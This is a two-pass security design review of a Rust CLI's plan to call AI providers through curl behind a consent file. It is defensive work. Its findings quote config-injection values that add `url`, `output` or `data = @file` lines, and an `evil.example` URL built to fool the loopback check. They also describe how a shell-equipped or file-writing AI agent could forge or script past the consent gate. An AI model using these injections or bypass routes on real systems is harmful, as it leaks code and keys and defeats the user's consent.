# Devil's Advocate Review: ST-30 plan, iteration 1

- Inputs: `04_plan.md` v1, `02_specs.md`, `01_story.md`, `03_archi.md`, `.ctdd/cadre/` (US-4, RG-4.2 to 4.5, CONFLIT-16, AMB-13, F-32, F-41, F-49), `crates/core/src/{ai,catalog,module}.rs`, `crates/cli/src/{main,call,store,modules}.rs`, `crates/cli/src/wiring/fake.rs`, `crates/cli/tests/{conformance,network,mcp}.rs`, `Cargo.lock`, `docs/decisions/ST-01-dependencies.md`, `scripts/lib/graph.py`.
- Date: 2026-12-07. Read by the planning session itself: not an independent read (light-cycle note); the findings below come from reading the code named, not from the specs' own claims.

## Overall verdict
**PASSE AVEC RÉSERVES.** The shape holds: the port is implemented without touching the core, authorization is a file the surfaces cannot write, and the rule that matters (`permitted`) is a pure function. The reserves are one blocking gap the sheet does not see (no HTTP client exists), two places where the sheet's wording would reopen the hole F-41 closed, and several mechanical traps of calling an external process with a secret.

## Findings

### [BLOQUANT] F-1: there is no HTTP client in the repository
- **Axis**: Dependencies · **Source**: `Cargo.lock` (no `reqwest`, `ureq`, `hyper`, `rustls`); `ST-01-dependencies.md` ("declared only when used", `reqwest` removed on 2026-11-05; `reqwest` 0.13 with rustls pulls `aws-lc-rs`, which compiles C); `CONTRIBUTING.md` ("a new shared dependency is a foundation amendment"); `arbitre-sources` (calls `gh` and `git`) · **Tasks**: T-3.
- **Description**: the sheet says "the crate `arbitre-ai` is born" and speaks of providers, never of how a request leaves the machine. The only declared client needs an async runtime and a C build, and a new dependency is an amendment needing Quentin's label.
- **Resolution**: default of A-1: call the system `curl` as the sources call `gh`; no dependency, so no amendment; the wire layer is independent of the runner, so an in-process client (needed by ST-19 anyway) replaces only `adapter.rs`. The choice goes to Quentin first; options b and c change T-3 and add a prior PR.

### [MAJEUR] F-2: "local" must be a property of the destination, not of a label or a stored flag
- **Axis**: Security · **Source**: cadre F-41; sheet ("un modèle local n'en a pas besoin") · **Tasks**: T-1, T-4.
- **Description**: a stored provider name `local` with a configurable endpoint exempts a call from the consent; if the endpoint can be anything, `local` is a consent bypass. The cadre asked this to be closed "in the criteria of ST-30, before ST-31 opens".
- **Resolution**: AC-4.5 and RG-ST30-1/3: the exemption is "the endpoint host is the loopback", checked at `ai use` **and** at every call (a hand-edited file is not trusted); remote endpoints are constants; the setting is not a catalogue action (AC-1.4). Host parsing is adversarial-tested (case 3, userinfo and suffix tricks, a property over random labels). The decision table of `permitted` is exhaustive (T-1).

### [MAJEUR] F-3: the key must not be on a command line
- **Axis**: Security · **Source**: any process list shows `argv` (`ps`, `/proc`); `curl -H "x-api-key: ..."` is the obvious call · **Tasks**: T-2, T-3.
- **Resolution**: RG-ST30-7: URL, headers and body go in a curl config on standard input (`--config -`); a shim `curl` in a test (`ARBITRE_CURL`, `test-actions`) records argv and stdin: the key must be absent from the first (case 29). The key also never enters an error or log (INV-ST30-4); provider error bodies are not surfaced (they can echo the request).

### [MAJEUR] F-4: a curl config is a second language: the prompt can inject options
- **Axis**: Security and integrity · **Source**: RG-ST30-7 · **Tasks**: T-2.
- **Description**: the prompt (diff excerpts: attacker-chosen text, since the PR is written by an agent) ends up in `data = "..."`. An unescaped quote and newline lets the text add `url = "http://evil"` or `output = "/home/.../x"` lines, which is a write of an arbitrary file and an exfiltration route, with the key in the same config.
- **Resolution**: the body is JSON (control characters already escaped by JSON, so no raw newline), then `\` and `"` are escaped; any other control character in a value is refused. Tested with a config parser over adversarial values including `x"\ndata = "evil` (case 18, wrong case: no escaping fails it). Option for later: write the body to a 0600 temporary file and pass `--data-binary @file` (adds a file, a cleanup and a race; not needed while the body is JSON).

### [MAJEUR] F-5: redirects and proxies can carry code or the key elsewhere
- **Axis**: Security · **Source**: curl defaults (a 3xx is not followed without `-L`, but `http_proxy` variables route `127.0.0.1` through a proxy; `https` may fall back across protocols) · **Tasks**: T-3.
- **Resolution**: never `-L`; `--proto =https` for remote, `=http,https` for local; `--noproxy '*'` for local, so a loopback call never leaves the machine through a configured proxy. Remote calls honour the proxy variables on purpose (this is how the observer sees them). A stub answering 302 is not followed (T-3).

### [MAJEUR] F-6: a developer's real consent must never be read by a test
- **Axis**: Reliability · **Source**: `conformance.rs` `check_6_network_open` runs every network-declared action against the open observer; the device directory defaults to the user's data directory · **Tasks**: T-3, T-4, T-5.
- **Description**: a maintainer who ran `arbitre ai consent claude` and exports a key would, on running the test suite, have conformance send a prompt to the real provider through the observer (open mode forwards).
- **Resolution**: RG-ST30-9: under `test-actions`, no `ARBITRE_AI_DIR` means no device directory and `NotConfigured`; the adapter also starts no process before `permitted` and the key (shim counter 0, T-3). The ignored live test sets its own directory.

### [MAJEUR] F-7: the consent file is the whole barrier: write it atomically, read it per call, trust only a regular file
- **Axis**: Security and integrity · **Source**: AC-4.3, F-32 · **Tasks**: T-1.
- **Description**: a torn write could read back as a different provider; a cached read would survive a revoke; a symlink at the path could point at attacker content.
- **Resolution**: temporary file plus rename, 0600 / 0700; read at every call; a non-regular file reads as absent; a body that does not decode (case 10) is absent. A killed writer leaves the previous state (T-1 test).

### [MAJEUR] F-8: the terminal gate does not stop an agent that has a shell (cadre F-49)
- **Axis**: Security · **Source**: cadre F-49; sheet's "limite assumée" · **Tasks**: T-4, T-6.
- **Description**: an agent with a shell (the main MCP client has one) can run `arbitre ai consent claude` under a pseudo-terminal and type the provider name: the gesture CONFLIT-16 reserves to the maintainer. It can equally run `curl`, `cat` the source and post it itself; the consent cannot be stronger than the user's own account.
- **Resolution**: kept as an assumed, written limit (AC-4.8, docs). Two cheap strengthenings are in the specs: the typed answer is the **provider name**, not `y` (a scripted `yes` does not pass), and consent is per provider and replaces the previous. A real strengthening is a decision for Quentin: consent through the pilot route behind the presence window (WebAuthn, ST-36), which an agent cannot satisfy (A-5, option b). Note the test of the terminal gate itself can only prove the refusal without a terminal in CI (T-4 says so).

### [MAJEUR] F-9: the first word `ai` can shadow a module
- **Axis**: Coherence · **Source**: `main.rs` (first word tested before the catalogue); `catalog.rs` `RESERVED_WORDS = ["memory","item","serve","mcp"]` is core and frozen (so `status-line` is not in it either) · **Tasks**: T-4.
- **Description**: a future module whose id is `ai` would be unreachable from the CLI.
- **Resolution**: INV-ST30-1 and a cli test that `modules::ids` never contains `ai`; the reservation is written in `CONTRIBUTING.md` beside `mcp`, `serve`, `status-line` (the ST-43 precedent).

### [MAJEUR] F-10: the port's errors carry no message, but the sheet asks for one that names the command
- **Axis**: Coherence · **Source**: `ai.rs` (`AiError` is `Copy`, four unit variants; the `ActionError` text is frozen: `ai not configured`) vs sheet ("avec un message qui renvoie à la commande") · **Tasks**: T-4.
- **Description**: the adapter cannot return the reason; a consumer that does `AiError::into()` shows `ai not configured` and nothing else, not even whether the cause is the consent or the key.
- **Resolution**: RG-ST30-9: `wiring::ai::error(AiError) -> ActionError` keeps the frozen id and builds the message from the current state (no settings / no consent for `<p>` / no key in `<VAR>`) and names `arbitre ai use` or `arbitre ai consent <p>`. ST-31 and ST-32 must call it (a line to carry in their briefs). Test: case 24's error message names the command.

### [MINEUR] F-11: adding an action to the fake module can break tests that list its actions exactly
- **Axis**: Reliability · **Source**: `tests/mcp.rs`, `tests/modules.rs` reference the fake actions; `conformance.rs` runs every action of every toggleable module in every subset (check 5) · **Tasks**: T-5.
- **Resolution**: T-5 greps and updates the exact lists; check 5 compares the full and the partial catalogue for the new action (both `ai_not_configured`), so it holds; `fake-a.ask` writes nothing (checks 3 and 4). Alternative if the list edits sprawl: a third fake instance `fake-ai`; not taken, it multiplies the subsets (`2^n`).

### [MINEUR] F-12: "no automatic call" needs a test, not an assertion
- **Axis**: Completeness · **Source**: sheet ("aucun appel automatique"), PROP-2, RG-1.2 · **Tasks**: T-5.
- **Resolution**: case 30: consent, settings and key all present; `module list`, `tools/list`, `fake-a.get` run; the shim and the observer see nothing. Guards against a future "warm up the provider" or "check the key at start" being added.

### [MINEUR] F-13: the vendors' wire formats are assumed from documentation
- **Axis**: Completeness · **Source**: H-2 · **Tasks**: T-5.
- **Description**: the stubs speak the format the code assumes, so they cannot catch a wrong header or field name for Anthropic, OpenAI or Mistral.
- **Resolution**: one `#[ignore = "ST-30: needs a real key; run by hand"]` live test per wire format (`claude`, `gpt` or `mistral`), run once by hand before ST-31 opens and noted in the PR; until then the PR says "wire formats not verified against a live service". The `Mistral` endpoint is checked in the same run.

### [MINEUR] F-14: timeouts need a ceiling and the parent must enforce it
- **Axis**: Reliability · **Source**: AMB-13, RG-4.5 · **Tasks**: T-3.
- **Description**: `--max-time` bounds the transfer; a hung DNS or a process that ignores it would hang the action (and `block_on` is single-thread).
- **Resolution**: RG-ST30-7: the parent kills the process at `timeout_ms + 2 s`; the sleeping-stub test asserts the return time. Cap and default in A-7.

## Axes without a finding
- **Authorization of the consent command**: no catalogue entry, so `pilot_only`, `check_pilot` and the conformance parity check do not apply; INV-ST30-1 and case 31 cover its absence from every surface.
- **Crate boundaries**: `arbitre-ai` -> `arbitre-core` is already in `graph.py`; `reqwest` and `keyring` stay out of the browser list; no `scripts/` change.
- **Frozen contract**: no schema, id or type change (the four `ai_*` ids exist).

## Recommendation
Go to phase 6 after Quentin's answer on A-1 (it fixes T-3) and a read of A-2 and A-5 (they decide how much the consent protects). The other defaults are reversible by one constant or one file.

---

# Independent review (second pass)

- Reviewer: an independent devil's advocate (phase 5), not the planning session. Method: specs, architecture, plan and arbitrations read first and findings formed before reading the section above; then the code (`crates/core/src/ai.rs`, `crates/cli/src/main.rs`, `crates/cli/tests/support/network.rs`, `crates/diff/src/{checkout,hook}.rs`, `crates/sources/src/{git,forge}.rs`, `scripts/lib/graph.py`) and **three behaviours of the system `curl` (8.7.1, macOS) run against a loopback server** (marked "verified" below). Findings F-15 and up continue the numbering above.
- Not verified: no live provider call, no Linux curl, no `cargo tree` of an HTTP crate (the `ureq` figures are from memory and flagged as such).

## Verdict (second pass)
**PASSE AVEC RÉSERVES, close to BLOQUÉ on F-16 and F-17.** The pure core (`permitted`, `confirmed`, consent codec) is sound and well tested. The reserves are all at the edges the plan leaves to "the system": what `curl` reads besides the config we hand it (F-16), what text reaches its option parser at all (F-15), what a same-user process can write without any terminal (F-17), and a loopback parser that is more surface than the problem needs (F-18). None needs a new dependency. **A-1's default (system `curl`) can stay, but only with F-15, F-16 and F-18 applied; if they are refused, switch to `ureq`.**

## Findings

### [MAJEUR] F-15: attacker text goes into curl's option parser; the escaping is sound but avoidable
- **Axis**: Security · **Source**: RG-ST30-7, case 18, T-2 · **Tasks**: T-2, T-3.
- **What is wrong**: the prompt (diff excerpts, attacker-chosen when the PR author is an agent) is embedded in `data = "..."` of a config language. Verified with curl 8.7.1: inside a quoted value `\\` and `\"` are decoded; **any other `\c` silently becomes `c`** (`{\q}` was sent as `{q}`); and **a `data` value starting with `@` makes curl read and send that file** (`data = "@/path"` sent the file's content). The plan's escaping (`\`, `"`, controls) is correct against these, and the JSON body starts with `{`, so the `@` form is not reachable today. But the whole safety rests on one hand-written escaper plus an invariant ("the body starts with `{`") that nothing asserts. A future wire format whose body begins with `@` (or an escaper bug) is an arbitrary file read and, with `output = ...` injection, an arbitrary file write, in the process that holds the key.
- **Failure scenario**: ST-31 adds a second wire shape and a body begins with `@`, or an escaper regression lets `"\n output = "/home/u/.ssh/authorized_keys` through for one prompt: file write and exfiltration from text a hostile PR author controls.
- **Fix to the plan** (a design with no attacker byte in the parser): the config on stdin carries **constants only** (URL, header names, the `x-api-key` value, `--max-time`, `--proto`) plus `data-binary = "@<path>"`, where `<path>` is a file the adapter just created itself: random name, `O_EXCL`, mode 0600, in the 0700 device directory, removed after the call (also on timeout and kill). The body never touches the config grammar. The key is the only user-chosen text in the config: accept it only if it matches `[A-Za-z0-9._-]+` (every vendor key does), else `NotConfigured`, so no escaping is needed anywhere and the control-character rule disappears (which also fixes F-24). Keep case 18, but as a test of the **real curl** (F-19). Cost: one temporary file and its cleanup, which F-4 of the first pass rejected as "a file, a cleanup and a race"; the race is nil in a 0700 directory with `O_EXCL`, and the prompt is the maintainer's own source, already on disk. Alternative with no body file: `--data-binary @-` on stdin and the key through `--header @<file>`; worse (key on disk).

### [MAJEUR] F-16: curl also reads `~/.curlrc` and its environment; the plan's "never `-L`, `--proto`" can be undone
- **Axis**: Security, reliability · **Source**: RG-ST30-7 (the argument list has no `-q`); F-5 above · **Tasks**: T-3.
- **What is wrong**: verified: with `--config -` curl **still loads `$HOME/.curlrc`** (a planted `header = ...` line appeared on every request; `-q` only counts as the **first** argument). A `.curlrc` is common (`location`, `fail`, `proxy`, `insecure`, `silent`).
- **Failure scenarios**: (1) a user's `.curlrc` has `location`: a 302 from the provider (or a MITM) is followed, and curl forwards custom headers such as `x-api-key` to the new host (only `Authorization` and cookies are dropped cross-host, to my knowledge of curl; not re-verified here); "never -L" of F-5 is void. (2) `fail` in `.curlrc`: a 401 becomes exit 22, not HTTP 401, so `KeyRefused` is reported as `Unreachable`; the shim-based status tests never see it. (3) `insecure` or `proxy` planted by anything with write access to the home directory: TLS verification off, key to a proxy.
- **Fix to the plan**: `-q` as the **first** argument (add to RG-ST30-7 and to case 29's argv assertion: first element is `-q`). The child environment is rebuilt from an allow-list (`PATH`, `HOME`, `HTTP(S)_PROXY`/`ALL_PROXY`/`NO_PROXY` in both cases, `SSL_CERT_FILE`, `SSL_CERT_DIR`, `CURL_CA_BUNDLE`, `LANG`), so the two other vendors' keys are not handed to a process that needs one (today the whole environment is inherited: `OPENAI_API_KEY` goes to the Anthropic call). `--proto-redir =https` as defence in depth. Spawn with curl's `stderr` null: the spec forbids output by the *tool* but never says what happens to curl's own stderr.

### [MAJEUR] F-17: consent is a plain JSON file; the terminal gate does not protect it from a same-user process that only writes files, and `ARBITRE_AI_DIR` is honoured in production
- **Axis**: Security · **Source**: A-5, AC-4.8, RG-ST30-2, glossary ("device directory ... resolved by `ARBITRE_AI_DIR`") · **Tasks**: T-1, T-4, T-6.
- **What is wrong**: AC-4.8 names two limits (a shell can run `curl`; a pty can drive the prompt). A third, **cheaper than a pty and needing no shell**, is unnamed: any process of the same user that can write a file (an IDE agent with a write-file tool, a build script, a dependency's post-install) writes `ai.json` and `ai-consent.json` by hand; both are tiny JSON with no secret and no integrity. 0600 does not stop the owner's own processes; the gesture is then ceremony for that class of actor. Second: `ARBITRE_AI_DIR` is honoured outside `test-actions`. The environment of `arbitre mcp` is set by the MCP client's config file, which an agent with a write tool can edit: point it at a directory the agent filled.
- **Failure scenario**: an agent in an editor, MCP-connected, no shell, writes `ai.json` (`claude`, a model) and `ai-consent.json` under the data directory, or sets `ARBITRE_AI_DIR` in the client's MCP entry. The next AI action (ST-31) sends diff excerpts to Anthropic. No terminal was involved. (I looked in the catalogue wiring for an action that writes an agent-chosen path into the data directory and found none: `diff.hook` writes a fixed script into a hooks directory, checkouts go to a temp directory, the clone is a registered existing path. So this is a same-user file write, not an MCP-surface path; the plan's claim for the MCP surface holds.)
- **Fix to the plan**: (1) AC-4.8 and the docs list this third limit, with the honest sentence "the consent file protects against the MCP surface and against a mistaken call, not against a process of your own account". (2) `ARBITRE_AI_DIR` becomes a `test-actions`-only override like `ARBITRE_CURL` (production: platform directory only). (3) Read-time checks in `consent.rs`: regular file, owned by the current uid, no group or world write bit, parent directory likewise; else "absent". (4) Decide with Quentin whether option (b) of A-5 must land **before ST-31** (see arbitrations, A-5, second pass). (5) A cli test over the whole catalogue (every action of every module, on CLI and MCP) that the device directory is byte-identical before and after: INV-ST30-3 is asserted and tested by nothing in the plan.

### [MAJEUR] F-18: the loopback check parses a URL with a hand-written parser, and `localhost` is resolved by someone else
- **Axis**: Security · **Source**: RG-ST30-1 `loopback`, A-4, case 3, T-1 · **Tasks**: T-1, T-3, T-4.
- **What is wrong**: the check is "our parser says loopback"; the connection is made by curl's parser and the resolver; any difference is a hole. The spec lists userinfo and suffix tricks but not `\` (`http://127.0.0.1\@evil.example`: parsers disagree on backslash), `?` or `#` before an `@`, percent-encoding, whitespace or control characters in the host, `LOCALHOST`, a trailing dot, a non-digit port, or IPv6 spellings other than `[::1]` (those fail closed, but are untested). And `localhost` is **resolved at call time** (`/etc/hosts`, then DNS depending on libc and curl version; `--noproxy '*'` only keeps a proxy out): where `localhost` does not map to loopback (a container with a custom resolver, a hostile resolver), the "local, no consent" call leaves the machine. There is also no restriction on the port.
- **Failure scenario**: `ai use local --endpoint 'http://127.0.0.1\@evil.example/'` (or any string the two parsers read differently) is stored, accepted by `loopback`, and curl connects to `evil.example`; no consent asked, code leaves. Or `localhost` resolving to a LAN address.
- **Fix to the plan**: do not store a URL for `local`. Store a **port** (`--port 11434`, integer 1 to 65535, default 11434) and build `http://127.0.0.1:<port>/v1/chat/completions` in code: the host is a constant, there is no parser, no `localhost`, no IPv6, no userinfo. Cases 2 and 3 and the `loopback` property collapse into "port parses or is refused", and INV-ST30-2 holds by construction (no host that came from a file ever reaches curl). Cost: no `--endpoint` for another host (already out of scope) and no IPv6-only servers (add `--ipv6` later). A stored `endpoint` key in an old `ai.json` is ignored.

### [MAJEUR] F-19: a test of the config escaper written against the author's model of curl cannot fail when the model is wrong (case 18, T-2)
- **Axis**: Tests · **Source**: T-2 completion ("round-trip through a small test parser of the config grammar") · **Tasks**: T-2, T-3.
- **What is wrong**: the escaper and its test parser come from the same belief about curl. Verified facts a naive parser would not encode: an unknown `\c` drops the backslash; `@` at the start of a `data` value reads a file; `~/.curlrc` is loaded (F-16). A parser that mirrors the escaper stays green while real curl behaves differently (another curl version, ` `, NUL, `\v`).
- **Fix to the plan**: the adversarial cases (case 18, a prompt beginning with `@/path/to/secret`, a 200 000-byte prompt, quote, backslash, `\q`, newline, `"\ndata = "x`) go through the **real `curl`** against the `tiny_http` loopback stub, asserting the stub received **exactly** the body bytes in one request, with `HOME` pointed at a directory holding a hostile `.curlrc` (and, if F-15's body file is taken, that the file is gone afterwards). Skip loudly, not silently, when `curl` is absent. The hand-written config parser is deleted (boy-scout: less code).

### [MAJEUR] F-20: the terminal gate's `stdin && stderr` is untested for each half
- **Axis**: Tests, security · **Source**: AC-4.1, RG-ST30-8, T-4 completion ("tested by its refusal with piped stdin") · **Tasks**: T-4.
- **What is wrong**: case 21 pipes stdin and, in CI, stderr is not a terminal either, so both operands are false; mutating `&&` to `||`, or dropping the stderr half, stays green. The stderr half matters: `echo claude | arbitre ai consent claude` with a terminal on stderr is the scripted bypass, and (stdin a pipe, stderr a terminal) is what a terminal-hosted harness can produce.
- **Failure scenario**: a refactor turns the gate into `stdin.is_terminal() || stderr.is_terminal()`; every test stays green; scripted consent passes.
- **Fix to the plan**: the gate is a pure function `may_prompt(stdin_tty: bool, stderr_tty: bool) -> bool` with its four-row truth table tested literally (only `true, true` passes); `consent` calls it with the `IsTerminal` results. The typed-line reader is tested over `BufRead`, including EOF without a newline and an oversized line (bounded read).

### [MINEUR] F-21: the remote path is never run for real in tests, and the stubs confirm the code against itself
- **Axis**: Tests · **Source**: T-3 ("a stub that answers 302 to a remote URL is not followed"), RG-ST30-7 (`--proto =https` for remote), F-13 · **Tasks**: T-3, T-5.
- **What is wrong**: `tiny_http` serves plain HTTP and `--proto =https` forbids it. Either the seam also loosens `--proto` (then the argv under test is not the shipped one) or the remote path is never executed. TLS, the real header names (`x-api-key`, `anthropic-version`) and the vendor shapes are exercised only by the `#[ignore]` live test (F-13): the stubs speak the format the code assumes.
- **Fix to the plan**: the shipped remote argv is asserted by the shim (case 29 extended: `-q` first, `--proto =https`, `--proto-redir =https`, no `-L`); the 302 test runs on the local path and says so; each wire body and header set is compared with the vendor's documented example **copied verbatim into the test with its URL**, not derived from the code; the PR says "wire formats not verified live" until the hand run is noted in `state.json`, and ST-31 does not start its cycle before that note.

### [MINEUR] F-22: timeout arithmetic and process plumbing are unspecified
- **Axis**: Edge cases · **Source**: RG-ST30-7, A-7 (the 300 000 ms cap is in the arbitration only) · **Tasks**: T-3.
- **What is wrong**: (1) `timeout_ms + 2 s` overflows `u64` for a huge caller value unless the cap is applied first. (2) `--max-time 0` means "no limit" in curl: `timeout_ms = 0` gives an unlimited transfer protected only by the parent kill. (3) the parent writes up to ~200 KB to curl's stdin: if curl exits early (bad option) the write fails with a broken pipe; a curl that stops reading blocks the writer before the deadline counts. (4) the 1 MiB stdout cap must stop reading (and kill), not read then discard.
- **Fix to the plan**: spec lines for `timeout_ms = clamp(1, 300_000)` before any arithmetic; the stdin write in its own thread, errors mapped to `Unreachable`, the deadline measured from spawn; tests for `timeout_ms = 0` and `u64::MAX`, a shim that exits at once without reading stdin (no panic, `Unreachable`), a shim that reads nothing and sleeps (returns by the deadline).

### [MINEUR] F-23: `curl` is found through `PATH` at every call
- **Axis**: Security · **Source**: RG-ST30-7, H-1; the `git`/`gh` precedent in `crates/sources` has the same shape but never carries a key on stdin · **Tasks**: T-3, T-4.
- **What is wrong**: a `curl` earlier in `PATH` (a user-writable `~/.local/bin`, a project `.envrc`) receives the key and the prompt. In-process `ureq` has no such step.
- **Fix to the plan**: try `/usr/bin/curl` first, `PATH` only as a fallback, and `ai use` prints which path will be used; plus F-16's allow-listed environment.

### [MINEUR] F-24: spec contradiction on control characters, which also hands an attacker a deterministic off-switch
- **Axis**: Coherence · **Source**: RG-ST30-7 ("the JSON body never holds a raw control character ... in practice only the URL and the key can trigger this") against the same paragraph ("any other control character in a value (below 0x20 or 0x7f) makes the call `Unreachable`") · **Tasks**: T-2.
- **What is wrong**: `serde_json` escapes characters below 0x20 but writes `0x7f` (DEL) raw (from my knowledge of serde_json; not run here). The body is a config value, so a prompt containing one DEL byte (a hunk of a hostile PR) would make every call `Unreachable`, reported as a network error (A-8's own caveat): a cheap denial of the AI function for that diff.
- **Fix to the plan**: disappears with F-15 (body in a file, key charset-restricted). If F-15 is refused: pre-escape DEL as `\u007f` in the JSON body and correct the spec sentence; add a test with a DEL in the prompt.

### [MINEUR] F-25: the PROP-2 observer proves nothing if curl ignores the proxy variables
- **Axis**: Tests · **Source**: case 24 and 25, `tests/support/network.rs` (sets the proxy variables and empties `NO_PROXY`) · **Tasks**: T-5.
- **What is wrong**: PROP-2 for `ai` rests on curl honouring those variables. A `~/.curlrc` with `noproxy` or `proxy` (F-16: no `-q`) or a different `CURL_HOME` changes what the observer sees: case 24's "zero attempts" passes vacuously, and case 25 could really connect with the fake key.
- **Fix to the plan**: with `-q` and the rebuilt environment the observer's variables are the only proxy source; the tests set `HOME` to an empty directory; case 24 is paired with a positive control (case 25 sees the attempt in the same harness).

## Honest comparison of A-1: system `curl` against `ureq`
| | system `curl` (with F-15 to F-18 applied) | `ureq` + rustls |
|---|---|---|
| New dependencies | none | `ureq`, a TLS stack (`rustls`, a certificate-roots crate, `ring` or `aws-lc-rs`) and `http`-family crates. **Not measured**: run `cargo tree` in a scratch crate before deciding; expect a few tens of transitive crates, no async runtime, and a C or assembly build for the crypto provider (so ST-01's "no C toolchain" argument weakens but does not vanish) |
| Foundation amendment | no | yes (decision record, label by Quentin alone); also pulls ST-19's choice forward |
| Secret exposure | key on a pipe to a child; needs `-q`, an environment allow-list, a fixed binary path (F-16, F-23) | key stays in process memory; no `PATH`, no `.curlrc`, no config grammar, no inherited environment |
| Attacker text in a parser | none if F-15 applies; otherwise one escaper | none: body is bytes handed to the library |
| Redirects, protocols, proxies | flags we must remember (`-q`, `--proto`, `--proto-redir`, `--noproxy`) | library API, compile-checked |
| Testing | real TLS never in CI; two layers (shim, stub) | the stub runs against the real client code; `https` still not in CI |
| Portability | curl version and distro variance | uniform |
| Cost of leaving it | wire layer survives; `adapter.rs` swapped (small) | same |

Reading: `ureq` is the better engineering answer to secret handling and injection, and the plan's reason to defer it (an amendment for a consumer two stories away) is legitimate. The `curl` default is acceptable **only** with the hardening above, and the plan must say it is a deliberate, bounded shortcut: a `ponytail:` comment naming the ceiling (child-process secret transport, `PATH`) and the upgrade path (ST-19's client). Recommendation: **keep A-1 (a) as default, with F-15, F-16 and F-18 as conditions**; if Quentin prefers to decide the client once for ST-30 and ST-19, answer (b) now and open the amendment first.

## Axes without a finding (second pass)
- **Core and frozen contract**: `Ai` and `AiError` are as described (`crates/core/src/ai.rs`: `AiError` is `Copy`, four unit variants, frozen ids); `arbitre-ai -> arbitre-core` is allowed in `scripts/lib/graph.py`. RAS.
- **`permitted` decision table, `confirmed`, consent codec**: pure, exhaustive, literal values, wrong cases named. RAS beyond F-17(3).
- **Catalogue and MCP reaching the settings**: `ai` is a first word before the catalogue; no catalogue action found writing an agent-chosen path into the data directory. RAS on the MCP surface (see F-17 for what remains).
- **Key in errors and logs**: INV-ST30-4 and the unsurfaced provider body are right; add curl's own stderr (F-16).

## Recommendation (second pass)
Return to the Planner for F-15, F-16, F-17, F-18, F-19, F-20 (they change T-1, T-2, T-3, T-4, T-6 and add one cli test). F-21 to F-25 can be folded in without another review round. Then to the Skeleton.

## Resolution of the second pass (planner, plan v3)
| Finding | Where folded |
|---|---|
| F-15 | RG-ST30-6 and 7 (constants-only config, body in a 0600 `O_EXCL` file, key `[A-Za-z0-9._-]+`, no escaper), T-2, T-3; first-pass F-4 superseded |
| F-16 | RG-ST30-7 (`-q` first, allow-listed environment, stderr null, `--proto-redir`), T-3, case 29 |
| F-17 | AC-4.8 (third limit), AC-4.9, RG-ST30-2 (read-time trust), RG-ST30-9 (`ARBITRE_AI_DIR` test-only), cases 32 and 33, T-1, T-4, T-5, T-6; A-5 question "before ST-31?" |
| F-18 | RG-ST30-1 (port, constant host), A-4, cases 2, 3, 9, T-1 |
| F-19 | T-3 (real curl, hostile `.curlrc`, hand-written parser test dropped), case 18 |
| F-20 | `may_prompt` (RG-ST30-2, T-1, T-4), case 21 |
| F-21 | T-2 (verbatim vendor examples), T-3 (remote argv asserted by the shim; the 302 test says it is local), live test |
| F-22 | RG-ST30-7 (clamp first, stdin thread, deadline from spawn, 1 MiB kill), case 34, T-3 |
| F-23 | RG-ST30-7 (`/usr/bin/curl` first, path printed by `ai use`) |
| F-24 | disappears with F-15 (no control-character rule) |
| F-25 | T-5 (empty `HOME`, case 24 paired with case 25) |
